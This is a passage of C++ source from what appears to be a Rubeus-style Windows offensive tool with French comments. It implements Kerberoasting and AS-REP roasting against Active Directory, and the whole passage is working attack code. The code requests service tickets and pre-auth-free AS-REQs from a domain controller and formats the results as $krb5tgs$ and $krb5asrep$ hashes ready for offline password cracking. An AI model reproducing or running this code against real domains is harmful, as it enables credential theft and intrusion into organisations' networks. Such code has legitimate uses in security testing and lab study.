        output << L"[!] QuerySecurityPackageInfo a échoué : 0x" << std::hex << status << std::endl;
        FreeCredentialsHandle(&credHandle);
        return output.str();
    }

    outBuffer.cbBuffer = pkgInfo->cbMaxToken;
    outBuffer.BufferType = SECBUFFER_TOKEN;
    outBuffer.pvBuffer = malloc(pkgInfo->cbMaxToken);
    FreeContextBuffer(pkgInfo);

    outBufferDesc.ulVersion = SECBUFFER_VERSION;
    outBufferDesc.cBuffers = 1;
    outBufferDesc.pBuffers = &outBuffer;

    // InitializeSecurityContext -> génère l'AP-REQ (équivalent de ticket.GetRequest())
    status = InitializeSecurityContextW(
        &credHandle,
        NULL,
        (SEC_WCHAR*)spn.c_str(),
        ISC_REQ_MUTUAL_AUTH | ISC_REQ_ALLOCATE_MEMORY,
        0,
        SECURITY_NATIVE_DREP,
        NULL,
        0,
        &ctxHandle,
        &outBufferDesc,
        &contextAttr,
        &expiry);

    if (status != SEC_E_OK && status != SEC_I_CONTINUE_NEEDED)
    {
        output << L"[!] InitializeSecurityContext a échoué : 0x"
            << std::hex << status << std::endl;
        free(outBuffer.pvBuffer);
        FreeCredentialsHandle(&credHandle);
        return output.str();
    }

    // requestBytes == contenu de outBuffer (l'AP-REQ Kerberos)
    std::vector<BYTE> requestBytes((BYTE*)outBuffer.pvBuffer,
        (BYTE*)outBuffer.pvBuffer + outBuffer.cbBuffer);

    output << L"[*] SPN : " << spn << std::endl;
    output << L"[*] Taille AP-REQ : " << requestBytes.size() << L" octets" << std::endl;

    if (outBuffer.pvBuffer)
        FreeContextBuffer(outBuffer.pvBuffer); // ISC_REQ_ALLOCATE_MEMORY
    DeleteSecurityContext(&ctxHandle);
    FreeCredentialsHandle(&credHandle);

    std::wostringstream hex;
    hex << L"[*] Premiers octets : ";
    size_t n = min(requestBytes.size(), (size_t)32);
    for (size_t i = 0; i < n; i++)
        hex << std::hex << std::setw(2) << std::setfill(L'0') << (int)requestBytes[i] << L" ";
    hex << L"\r\n";
    output << hex.str();

    // Détection wrapper GSS-API (0x60 = [APPLICATION 0] InitialContextToken)
    if (requestBytes[0] == 0x60)
    {
        output << L"[*] Wrapper GSS-API détecté, extraction de l'AP-REQ...\r\n";

        // Chercher TOK_ID (01 00) suivi de 0x6E ([APPLICATION 14] AP-REQ)
        bool found = false;
        for (size_t i = 0; i + 2 < requestBytes.size(); i++)
        {
            if (requestBytes[i] == 0x01 && requestBytes[i + 1] == 0x00
                && requestBytes[i + 2] == 0x6E)
            {
                requestBytes.erase(requestBytes.begin(), requestBytes.begin() + i + 2);
                found = true;
                break;
            }
        }

        if (!found)
        {
            output << L"[X] AP-REQ introuvable dans le token GSS\r\n";
            return output.str();
        }

        output << L"[*] AP-REQ extrait, nouvelle taille : "
            << requestBytes.size() << L" octets\r\n";
    }

    Asn1 apRep;
    if (!ParseAsn(requestBytes, apRep))
    {
        output << L"\r\n [X] Error during request for SPN " << spn
            << L" : failed to parse ASN.1 data\r\n";
        return output.str();
    }

    if (apRep.tag != 14)
    {
        output << L"\r\n[X] Incorrect ASN application tag. Expected 14, but got "
            << apRep.tag << L".\r\n";
        return output.str();
    }

    long encType = 0;

    if (apRep.sub.empty())
    {
        output << L"\r\n [X] Error during request for SPN " << spn
            << L" : invalid ASN structure\r\n";
        return output.str();
    }

    std::wstring tgs_domain = L"BUG";

    for (const Asn1& elem : apRep.sub[0].sub)
    {
        if (elem.tag != 3) continue;           // [3] ticket
        if (elem.sub.empty() || elem.sub[0].sub.empty()) continue;
        for (const Asn1& t : elem.sub[0].sub[0].sub)
        {
            if (t.tag == 1 && !t.sub.empty())  // [1] realm
            {
                tgs_domain = std::wstring(
                    t.sub[0].data.begin(), t.sub[0].data.end());
                break;
            }
        }
        break;
    }

    for (const Asn1& elem : apRep.sub[0].sub)
    {
        if (elem.tag != 3) continue;
        if (elem.sub.empty() || elem.sub[0].sub.empty()) continue;

        for (const Asn1& elem2 : elem.sub[0].sub[0].sub)
        {
            if (elem2.tag != 3) continue;
            if (elem2.sub.empty()) continue;

            for (const Asn1& elem3 : elem2.sub[0].sub)
            {
                if (elem3.sub.empty()) continue;

                if (elem3.tag == 0)
                {
                    encType = elem3.sub[0].GetInteger();
                }

                if (elem3.tag == 2)
                {
                    std::wstring cipherText = BytesToHex(elem3.sub[0].GetOctetString());
                    std::wstring hash;

                    if (encType == 18 || encType == 17)
                    {
                        if (cipherText.length() < 24) continue;
                        size_t checksumStart = cipherText.length() - 24;
                        std::wostringstream h;
                        h << L"$krb5tgs$" << encType << L"$"
                            << L"USER" << L"$" << tgs_domain << L"$"
                            << cipherText.substr(checksumStart) << L"$"
                            << cipherText.substr(0, checksumStart);
                        hash = h.str();
                    }

                    else // encType == 23
                    {
                        if (cipherText.length() < 32) continue;

                        std::wostringstream h;
                        h << L"$krb5tgs$" << encType << L"$*" << L"USER" << L"$"
                            << tgs_domain << L"$" << spn << L"*$"
                            << cipherText.substr(0, 32) << L"$"
                            << cipherText.substr(32);
                        hash = h.str();
                    }

                    output << hash << L"\r\n";
                }
            }
        }
    }

    return output.str();;
}




// Résoudre le DC : retourne l'IP du DC pour le domaine (DsGetDcName)
static std::wstring GetDCIP(const std::wstring& domain, std::wstring& dcName)
{
    DOMAIN_CONTROLLER_INFOW* dci = nullptr;
    DWORD r = DsGetDcNameW(NULL, domain.c_str(), NULL, NULL,
        DS_DIRECTORY_SERVICE_REQUIRED | DS_RETURN_DNS_NAME, &dci);
    if (r != ERROR_SUCCESS || !dci)
        return L"";
    dcName = dci->DomainControllerName; // ex: \\DC01.sevenkingdoms.local
    if (dcName.substr(0, 2) == L"\\\\") dcName = dcName.substr(2);
    NetApiBufferFree(dci);
    return dcName;
}

// Envoyer reqBytes en UDP port 88, retourne la réponse (vide si échec)
// Kerberos sur TCP : trame = 4 octets big-endian (longueur) + données
static std::vector<BYTE> SendBytesTCP(const std::wstring& dcHost, USHORT port,
    const std::vector<BYTE>& reqBytes)
{
    std::vector<BYTE> response;

    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
        return response;

    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) { WSACleanup(); return response; }

    DWORD timeout = 5000;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (char*)&timeout, sizeof(timeout));
    setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (char*)&timeout, sizeof(timeout));

    sockaddr_in dest = {};
    dest.sin_family = AF_INET;
    dest.sin_port = htons(port);

    // Résolution du nom d'hôte
    ADDRINFOW hints = {}, * res = nullptr;
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (GetAddrInfoW(dcHost.c_str(), NULL, &hints, &res) != 0 || !res)
    {
        closesocket(sock); WSACleanup(); return response;
    }
    dest.sin_addr = ((sockaddr_in*)res->ai_addr)->sin_addr;
    FreeAddrInfoW(res);

    // Connexion TCP
    if (connect(sock, (sockaddr*)&dest, sizeof(dest)) == SOCKET_ERROR)
    {
        closesocket(sock); WSACleanup(); return response;
    }

    // Préfixer la requête de sa longueur sur 4 octets big-endian
    std::vector<BYTE> frame(4 + reqBytes.size());
    DWORD len = (DWORD)reqBytes.size();
    frame[0] = (BYTE)(len >> 24);
    frame[1] = (BYTE)(len >> 16);
    frame[2] = (BYTE)(len >> 8);
    frame[3] = (BYTE)(len);
    memcpy(frame.data() + 4, reqBytes.data(), reqBytes.size());

    // Envoi
    int sent = send(sock, (char*)frame.data(), (int)frame.size(), 0);
    if (sent == SOCKET_ERROR)
    {
        closesocket(sock); WSACleanup(); return response;
    }

    // Réception : d'abord les 4 octets de longueur
    BYTE lenBuf[4];
    int received = 0;
    while (received < 4)
    {
        int r = recv(sock, (char*)lenBuf + received, 4 - received, 0);
        if (r <= 0) { closesocket(sock); WSACleanup(); return response; }
        received += r;
    }

    DWORD respLen = ((DWORD)lenBuf[0] << 24) | ((DWORD)lenBuf[1] << 16) |
        ((DWORD)lenBuf[2] << 8) | (DWORD)lenBuf[3];

    // Puis les données
    response.resize(respLen);
    received = 0;
    while (received < (int)respLen)
    {
        int r = recv(sock, (char*)response.data() + received, respLen - received, 0);
        if (r <= 0) { closesocket(sock); WSACleanup(); return response; }
        received += r;
    }

    closesocket(sock);
    WSACleanup();
    return response;
}


// ---------------------------------------------------------------
// Encodeur DER minimal (pour construire l'AS-REQ)
// ---------------------------------------------------------------


// Convertir un wstring en string ASCII (realm / userName sont ASCII en pratique)
static std::string WToA(const std::wstring& w)
{
    std::string s;
    for (wchar_t c : w) s += (char)c;
    return s;
}

// PrincipalName ::= SEQUENCE { name-type[0] INTEGER, name-string[1] SEQUENCE OF GeneralString }
static void DerAppendPrincipalName(std::vector<BYTE>& out,
    const std::vector<std::string>& parts)
{
    std::vector<BYTE> seq;

    // name-type [0] : 1 = NT-PRINCIPAL, 2 = NT-SRV-INST
    std::vector<BYTE> nt;
    DerAppendInteger(nt, parts.size() > 1 ? 2 : 1);
    DerAppendContext(seq, 0, nt);

    // name-string [1] SEQUENCE OF GeneralString
    std::vector<BYTE> names;
    for (const auto& p : parts)
        DerAppendGeneralString(names, p);
    std::vector<BYTE> namesSeq;
    DerAppendTLV(namesSeq, 0x30, names);
    DerAppendContext(seq, 1, namesSeq);

    DerAppendTLV(out, 0x30, seq);
}

// Construit l'AS-REQ sans pre-auth
static std::vector<BYTE> BuildASReq(const std::wstring& userName,
    const std::wstring& domain, long etype)
{
    std::string user = WToA(userName);
    std::string realm = WToA(domain);

    // padata [1] : SEQUENCE OF (vide)  -> on l'omet carrément quand pas de preauth
    // (le champ est optionnel dans le RFC)

    // req-body [4]
    std::vector<BYTE> reqBody;

    // kdc-options [0] BIT STRING : 0x40810010 (typique)
    {
        std::vector<BYTE> bs = { 0x00, 0x40, 0x81, 0x00, 0x10 };
        DerAppendTLV(bs, bs[0], {}); // placeholder - on refait proprement :
    }
    {
        std::vector<BYTE> content = { 0x00, 0x40, 0x81, 0x00, 0x10 };
        std::vector<BYTE> bitstr;
        DerAppendTLV(bitstr, 0x03, content);
        DerAppendContext(reqBody, 0, bitstr);
    }

    // cname [1] PrincipalName (l'utilisateur cible)
    {
        std::vector<BYTE> p;
        DerAppendPrincipalName(p, { user });
        DerAppendContext(reqBody, 1, p);
    }

    // realm [2] GeneralString
    {
        std::vector<BYTE> r;
        DerAppendGeneralString(r, realm);
        DerAppendContext(reqBody, 2, r);
    }

    // sname [3] PrincipalName : krbtgt/REALM
    {
        std::vector<BYTE> p;
        DerAppendPrincipalName(p, { "krbtgt", realm });
        DerAppendContext(reqBody, 3, p);
    }

    // till [5] GeneralizedTime : 20370913024805Z (classique Rubeus)
    {
        const char* till = "20370913024805Z";
        std::vector<BYTE> content(till, till + strlen(till));
        std::vector<BYTE> gt;
        DerAppendTLV(gt, 0x18, content);
        DerAppendContext(reqBody, 5, gt);
    }

    // nonce [7] INTEGER (pseudo-aléatoire)
    {
        std::vector<BYTE> n;
        DerAppendInteger(n, (long)(GetTickCount() ^ 0x5EEDFACE));
        DerAppendContext(reqBody, 7, n);
    }

    // etype [8] SEQUENCE OF INTEGER : [etype] (+ aes256/aes128 en fallback pour rc4)
    {
        std::vector<BYTE> etypes;
        DerAppendInteger(etypes, etype);
        if (etype == 23) // rc4 : proposer aussi aes en fallback
        {
            DerAppendInteger(etypes, 18);
            DerAppendInteger(etypes, 17);
        }
        std::vector<BYTE> etypesSeq;
        DerAppendTLV(etypesSeq, 0x30, etypes);
        DerAppendContext(reqBody, 8, etypesSeq);
    }

    // req-body séquence
    std::vector<BYTE> reqBodySeq;
    DerAppendTLV(reqBodySeq, 0x30, reqBody);

    // AS-REQ [APPLICATION 10]
    std::vector<BYTE> asReq;
    {
        // pvno [1] = 5
        std::vector<BYTE> pvno;
        DerAppendInteger(pvno, 5);
        DerAppendContext(asReq, 1, pvno);

        // msg-type [2] = 10 (AS-REQ)
        std::vector<BYTE> mt;
        DerAppendInteger(mt, 10);
        DerAppendContext(asReq, 2, mt);

        // req-body [4]
        DerAppendContext(asReq, 4, reqBodySeq);
    }

    std::vector<BYTE> inner;
    DerAppendTLV(inner, 0x30, asReq);
    std::vector<BYTE> result;
    DerAppendTLV(result, 0x6A, inner); // [APPLICATION 10] = 0x6A
    return result;
}

// ---------------------------------------------------------------
// GetASRepHash : AS-REP roasting
// ---------------------------------------------------------------

// requestedEType : "rc4" (default), "aes128", "aes256"
std::wstring GetASRepHash(const std::wstring& userName,
    const std::wstring& domain,
    const std::wstring& domainController,
    const std::wstring& requestedEType)
{
    std::wstringstream output;

    // Résolution du DC
    std::wstring dcName;
    if (!domainController.empty())
    {
        dcName = domainController;
    }
    else
    {
        dcName = GetDCIP(domain, dcName);
        if (dcName.empty())
        {
            output << L"[!] Impossible de résoudre le DC pour " << domain << std::endl;
            return output.str();
        }
    }

    output << L"[*] Building AS-REQ (w/o preauth) for: '"
        << domain << L"\\" << userName << L"'" << std::endl;

    std::vector<BYTE> reqBytes;
    std::vector<BYTE> response;
    Asn1 responseAsn;
    long responseTag = -1;

    // Lambda pour factoriser envoi + parsing
    auto sendAndParse = [&](int etype) -> bool
    {
        reqBytes = BuildASReq(userName, domain, etype);
        response = SendBytesTCP(dcName, 88, reqBytes);
        if (response.empty())
        {
            output << L"[!] Pas de réponse du KDC" << std::endl;
            return false;
        }
        responseAsn.clear();
        if (!ParseAsn(response, responseAsn))
        {
            output << L"[!] Échec parsing ASN.1 de la réponse" << std::endl;
            return false;
        }
        responseTag = responseAsn.tag;
        return true;
    };

    if (requestedEType == L"rc4")
    {
        if (!sendAndParse(23))
            return output.str();
    }
    else if (requestedEType == L"aes" || requestedEType == L"aes128")
    {
        // Envoi AES128 directement
        if (!sendAndParse(128))
            return output.str();

        if (responseTag == 30)
        {
            // AES128 refusé (ETYPE_NOSUPP), tentative AES256
            output << L"[*] AES128 refusé, tentative AES256..." << std::endl;
            if (!sendAndParse(256))
                return output.str();
        }
    }
    else if (requestedEType == L"aes256")
    {
        if (!sendAndParse(256))
            return output.str();
    }
    else
    {
        output << L"[!] EType non supporté : " << requestedEType << std::endl;
        return output.str();
    }


    if (!ParseAsn(response, responseAsn))
    {
        output << L"[!] Échec parsing ASN.1 final" << std::endl;
        return output.str();
    }

    if (responseTag == 11) // AS-REP
    {
        output << L"[+] AS-REQ w/o preauth successful!" << std::endl;

        // Helper : cherche un enfant par tag dans un niveau donné
        auto findChild = [](const Asn1& parent, long tag) -> const Asn1*
        {
            for (const auto& c : parent.sub)
                if (c.tag == tag)
                    return &c;
            return nullptr;
        };

        // Racine [APP 11] -> SEQUENCE KDC-REP (premier enfant)
        if (responseAsn.sub.empty())
        {
            output << L"[!] Structure AS-REP invalide" << std::endl;
            return output.str();
        }
        const Asn1* kdcRep = &responseAsn.sub[0];

        // enc-part [6]
        const Asn1* encPart = findChild(*kdcRep, 6);
        if (!encPart || encPart->sub.empty())
        {
            output << L"[!] enc-part [6] introuvable dans l'AS-REP" << std::endl;
            return output.str();
        }

        // [6] contient SEQUENCE EncryptedData { etype[0], kvno[1], cipher[2] }
        const Asn1& encData = encPart->sub[0];

        long encType = 0;
        std::vector<BYTE> cipher;

        const Asn1* etypeElt = findChild(encData, 0);
        const Asn1* cipherElt = findChild(encData, 2);

        if (etypeElt && !etypeElt->sub.empty())
            encType = etypeElt->sub[0].GetInteger();

        if (cipherElt && !cipherElt->sub.empty())
            cipher = cipherElt->sub[0].GetOctetString();

        if (cipher.empty())
        {
            output << L"[!] Cipher introuvable dans l'AS-REP" << std::endl;
            return output.str();
        }

        std::wstring repHash = BytesToHex(cipher);
        std::wstring hashString;

        // Sécurité : jamais moins de 24 chars de checksum
        if (repHash.length() <= 24)
        {
            output << L"[!] Cipher trop court (" << repHash.length() << L" hex)" << std::endl;
            return output.str();
        }

        if (encType == 17 || encType == 18) // AES128 / AES256
        {
            size_t cs = repHash.length() - 24;
            std::wostringstream h;
            h << L"$krb5asrep$" << encType << L"$" << userName << L"$" << domain
                << L"$" << repHash.substr(cs) << L"$" << repHash.substr(0, cs);
            hashString = h.str();
        }
        else // rc4 (etype 23)
        {
            std::wstring r = repHash;
            r.insert(32, L"$");
            std::wostringstream h;
            h << L"$krb5asrep$23$" << userName << L"@" << domain << L":" << r;
            hashString = h.str();
        }

        output << L"[*] AS-REP hash (etype " << encType << L"):\r\n\r\n";
        output << hashString << L"\r\n\r\n";
    }
    else if (responseTag == 30) // KRB-ERROR
    {
        long errCode = -1;
        if (!responseAsn.sub.empty())
        {
            for (const Asn1& e : responseAsn.sub[0].sub)
            {
                if (e.tag == 6 && !e.sub.empty())
                {
                    errCode = e.sub[0].GetInteger();
                    break;
                }
            }
        }
        output << L"\r\n[X] KRB-ERROR (" << errCode << L")";
        if (errCode == 25)
            output << L" : KDC_ERR_PREAUTH_REQUIRED (compte non roastable)";
        else if (errCode == 6)
            output << L" : KDC_ERR_C_PRINCIPAL_UNKNOWN (utilisateur inexistant)";
        output << L"\r\n";
    }
    else
    {
        output << L"\r\n[X] Tag applicatif inconnu : " << responseTag << std::endl;
    }

    return output.str();
}